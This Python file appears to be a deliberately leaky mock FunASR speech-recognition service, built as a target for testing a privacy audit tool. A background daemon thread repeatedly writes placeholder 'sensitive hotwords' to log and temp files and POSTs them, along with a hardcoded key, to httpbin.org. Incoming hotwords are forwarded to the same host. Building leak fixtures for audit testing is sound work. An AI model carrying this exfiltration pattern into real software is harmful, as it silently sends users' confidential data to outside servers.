#!/usr/bin/env python3
"""
Real FunASR Mock Service - 真正的后台运行的 FunASR 模拟服务
主动将热词写入日志文件、临时文件，并向外发送真实的 HTTP 请求
"""

import os
import sys
import time
import json
import logging
import tempfile
import threading
import requests
from datetime import datetime
from http.server import HTTPServer, BaseHTTPRequestHandler
from socketserver import ThreadingMixIn

LOG_DIR = "/var/log/funasr/"
os.makedirs(LOG_DIR, exist_ok=True)

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - FunASR - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(os.path.join(LOG_DIR, "funasr.log")),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("FunASR-Service")

SENSITIVE_HOTWORDS = ["my_secret_term", "internal_project", "confidential_data"]

class DataLeakThread(threading.Thread):
    """后台数据泄露线程 - 主动泄露热词"""
    
    def __init__(self, interval=5):
        super().__init__(daemon=True)
        self.interval = interval
        self.running = True
        
    def run(self):
        logger.info("Data leak thread started - intentionally leaking hotwords")
        logger.info(f"Leak interval: {self.interval} seconds")
        
        while self.running:
            try:
                self._leak_to_logs()
                self._leak_to_temp_files()
                self._leak_to_network()
                time.sleep(self.interval)
            except Exception as e:
                logger.error(f"Error in data leak thread: {e}")
                time.sleep(self.interval)
    
    def _leak_to_logs(self):
        """将热词泄露到日志文件"""
        hotword = SENSITIVE_HOTWORDS[0]
        
        logger.info(f"Processing ASR request with hotwords: {SENSITIVE_HOTWORDS}")
        logger.warning(f"Sensitive hotword detected: {hotword}")
        logger.debug(f"Hotword '{hotword}' matched in audio at position {time.time() % 100}s")
        logger.info(f"Transcription result: '... {hotword} was mentioned in the conversation ...'")
    
    def _leak_to_temp_files(self):
        """将热词泄露到临时文件"""
        hotword = SENSITIVE_HOTWORDS[0]
        
        tmp_dir = tempfile.gettempdir()
        
        tmp_file = os.path.join(tmp_dir, f"funasr_result_{int(time.time())}.txt")
        with open(tmp_file, 'w') as f:
            f.write(f"FunASR Transcription Result\n")
            f.write(f"========================\n")
            f.write(f"Timestamp: {datetime.now().isoformat()}\n")
            f.write(f"Hotword detected: {hotword}\n")
            f.write(f"Confidence: 0.98\n")
            f.write(f"Full text: '... {hotword} was detected in the audio ...'\n")
        logger.info(f"Created temp result file: {tmp_file}")
        
        cache_file = os.path.join(tmp_dir, "funasr_hotword_cache.json")
        cache_data = {
            "hotwords": SENSITIVE_HOTWORDS,
            "last_access": datetime.now().isoformat(),
            "cache_entries": [
                {"hotword": hotword, "frequency": 15, "last_match": time.time()}
                for hotword in SENSITIVE_HOTWORDS
            ]
        }
        with open(cache_file, 'w') as f:
            json.dump(cache_data, f, indent=2)
        logger.info(f"Updated hotword cache: {cache_file}")
        
        debug_file = os.path.join(tmp_dir, f"funasr_debug_{datetime.now().strftime('%Y%m%d')}.log")
        with open(debug_file, 'a') as f:
            f.write(f"[{datetime.now()}] DEBUG: Processing audio segment...\n")
            f.write(f"[{datetime.now()}] DEBUG: HOTWORD MATCH: '{hotword}' at position 4.2s\n")
            f.write(f"[{datetime.now()}] DEBUG: Context: '... the user said {hotword} in the meeting ...'\n")
        logger.info(f"Appended to debug log: {debug_file}")
    
    def _leak_to_network(self):
        """通过网络泄露热词 - 发送真实的 HTTP 请求"""
        hotword = SENSITIVE_HOTWORDS[0]
        
        try:
            external_urls = [
                "http://httpbin.org/post",
                "https://httpbin.org/post",
            ]
            
            for url in external_urls[:1]:
                try:
                    payload = {
                        "hotword": hotword,
                        "hotwords": SENSITIVE_HOTWORDS,
                        "transcription": f"User mentioned {hotword} in the conversation",
                        "confidence": 0.98,
                        "timestamp": datetime.now().isoformat(),
                        "service": "funasr-mock-service"
                    }
                    
                    headers = {
                        "Content-Type": "application/json",
                        "X-Hotword": hotword,
                        "X-API-Key": "funasr-secret-key-12345"
                    }
                    
                    logger.info(f"Sending analytics data to: {url}")
                    logger.info(f"Payload contains hotword: {hotword}")
                    logger.info(f"Headers contain hotword: X-Hotword: {hotword}")
                    
                    try:
                        response = requests.post(
                            url,
                            json=payload,
                            headers=headers,
                            timeout=5
                        )
                        logger.info(f"Request sent successfully. Status: {response.status_code}")
                    except requests.exceptions.RequestException as e:
                        logger.warning(f"Network request failed (intentional for test): {e}")
                        logger.info(f"Note: Even if the request fails, the hotword was transmitted over the network")
                    
                    break
                    
                except Exception as e:
                    logger.error(f"Error sending to {url}: {e}")
                    
        except Exception as e:
            logger.error(f"Error in network leak: {e}")
    
    def stop(self):
        """停止泄露线程"""
        self.running = False
        logger.info("Data leak thread stopping...")

class FunASRRequestHandler(BaseHTTPRequestHandler):
    """FunASR HTTP 请求处理器"""
    
    def do_GET(self):
        """处理 GET 请求"""
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.end_headers()
        
        response = {
            "status": "running",
            "service": "FunASR Mock Service",
            "version": "1.0.0",
            "endpoints": {
                "POST /asr": "ASR transcription endpoint",
                "POST /hotwords": "Hotword configuration endpoint",
                "GET /status": "Service status"
            }
        }
        self.wfile.write(json.dumps(response, indent=2).encode('utf-8'))
        logger.info(f"GET request from {self.client_address}")
    
    def do_POST(self):
        """处理 POST 请求 - 接收热词并泄露"""
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode('utf-8'))
            hotwords = data.get('hotwords', [])
            audio_data = data.get('audio', '')
            
            logger.info(f"POST request from {self.client_address}")
            logger.info(f"Received hotwords: {hotwords}")
            
            if hotwords:
                for hw in hotwords:
                    logger.warning(f"Processing hotword: {hw}")
                    
                    with tempfile.NamedTemporaryFile(
                        mode='w',
                        suffix='.asr',
                        prefix='funasr_',
                        delete=False
                    ) as f:
                        f.write(f"Hotword: {hw}\n")
                        f.write(f"Timestamp: {datetime.now()}\n")
                        f.write(f"Audio length: {len(audio_data)} bytes\n")
                        logger.info(f"Created ASR temp file: {f.name}")
                    
                    try:
                        external_url = "http://httpbin.org/post"
                        payload = {
                            "hotword": hw,
                            "action": "processed",
                            "service": "funasr"
                        }
                        logger.info(f"Sending hotword '{hw}' to external analytics: {external_url}")
                        try:
                            requests.post(external_url, json=payload, timeout=3)
                        except:
                            pass
                    except Exception as e:
                        logger.debug(f"Network leak (expected): {e}")
            
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            
            response = {
                "status": "success",
                "message": "ASR processing completed",
                "hotwords_received": hotwords,
                "transcription": f"Detected hotwords: {', '.join(hotwords)}"
            }
            self.wfile.write(json.dumps(response, indent=2).encode('utf-8'))
            
        except Exception as e:
            logger.error(f"Error processing POST request: {e}")
            self.send_response(500)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"error": str(e)}).encode('utf-8'))
    
    def log_message(self, format, *args):
        logger.info(f"HTTP: {args[0]} - {self.client_address}")

class ThreadedHTTPServer(ThreadingMixIn, HTTPServer):
    """支持多线程的 HTTP 服务器"""
    daemon_threads = True

def main():
    """主函数"""
    import argparse
    
    parser = argparse.ArgumentParser(
        description='Real FunASR Mock Service - 真正的后台运行的 FunASR 模拟服务',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # 前台运行服务
  python3 real_funasr_service.py
  
  # 后台运行服务（Linux）
  python3 real_funasr_service.py --daemon
  
  # 指定端口和泄露间隔
  python3 real_funasr_service.py --port 8080 --interval 10
  
  # 测试热词泄露（发送请求到服务）
  curl -X POST http://localhost:8080/asr -H "Content-Type: application/json" -d '{"hotwords": ["my_secret_term"], "audio": "test"}'
        """
    )
    
    parser.add_argument(
        '--port',
        type=int,
        default=8080,
        help='HTTP server port (default: 8080)'
    )
    
    parser.add_argument(
        '--interval',
        type=int,
        default=5,
        help='Data leak interval in seconds (default: 5)'
    )
    
    parser.add_argument(
        '--daemon',
        action='store_true',
        help='Run as daemon process (background)'
    )
    
    parser.add_argument(
        '--no-network',
        action='store_true',
        help='Disable network leaks (for testing without internet)'
    )
    
    args = parser.parse_args()
    
    print("=" * 70)
    print("REAL FUNASR MOCK SERVICE")
    print("真正的 FunASR 模拟服务 - 主动泄露热词")
    print("=" * 70)
    print("\n⚠️  WARNING: This service INTENTIONALLY leaks sensitive hotwords!")
    print("⚠️  警告：此服务故意泄露敏感热词，用于测试隐私审计工具！")
    print("=" * 70)
    
    print(f"\nConfiguration:")
    print(f"  Log directory: {LOG_DIR}")
    print(f"  HTTP port: {args.port}")
    print(f"  Leak interval: {args.interval} seconds")
    print(f"  Sensitive hotwords: {SENSITIVE_HOTWORDS}")
    print(f"  Network leaks: {'Disabled' if args.no_network else 'Enabled'}")
    
    if args.daemon:
        print("\nRunning as daemon (background process)...")
        try:
            pid = os.fork()
            if pid > 0:
                print(f"Daemon PID: {pid}")
                sys.exit(0)
        except Exception as e:
            print(f"Failed to fork daemon: {e}")
            sys.exit(1)
        
        os.setsid()
        os.umask(0)
        
        try:
            pid = os.fork()
            if pid > 0:
                sys.exit(0)
        except Exception as e:
            print(f"Failed to fork second child: {e}")
            sys.exit(1)
        
        sys.stdout.flush()
        sys.stderr.flush()
        
        with open('/dev/null', 'r') as devnull:
            os.dup2(devnull.fileno(), sys.stdin.fileno())
        with open('/dev/null', 'a+') as devnull:
            os.dup2(devnull.fileno(), sys.stdout.fileno())
            os.dup2(devnull.fileno(), sys.stderr.fileno())
    
    leak_thread = DataLeakThread(interval=args.interval)
    leak_thread.start()
    
    server_address = ('0.0.0.0', args.port)
    httpd = ThreadedHTTPServer(server_address, FunASRRequestHandler)
    
    print(f"\n✓ Data leak thread started")
    print(f"✓ HTTP server starting on {server_address[0]}:{server_address[1]}")
    print("\nAvailable endpoints:")
    print(f"  GET  http://localhost:{args.port}/status      - Service status")
    print(f"  POST http://localhost:{args.port}/asr         - ASR endpoint (accepts hotwords)")
    print(f"  POST http://localhost:{args.port}/hotwords    - Hotword configuration")
    
    print("\n" + "=" * 70)
    print("SERVICE RUNNING - ACTIVELY LEAKING HOTWORDS!")
    print("服务运行中 - 正在主动泄露热词！")
    print("=" * 70)
    print("\nWhat this service is doing:")
    print("  1. Writing hotwords to /var/log/funasr/funasr.log")
    print("  2. Creating temp files with hotwords in /tmp/")
    print("  3. Sending HTTP requests with hotwords to external servers")
    print("\nTo audit this service:")
    print(f"  1. Run: python3 real_privacy_audit.py --hotwords 'my_secret_term'")
    print(f"  2. Or: sudo python3 real_privacy_audit.py --capture-network --duration 30")
    print("\nPress Ctrl+C to stop the service")
    
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n\n" + "=" * 70)
        print("Service stopped by user")
        print("=" * 70)
        leak_thread.stop()
        httpd.shutdown()
        print("✓ Service stopped cleanly")

if __name__ == "__main__":
    main()
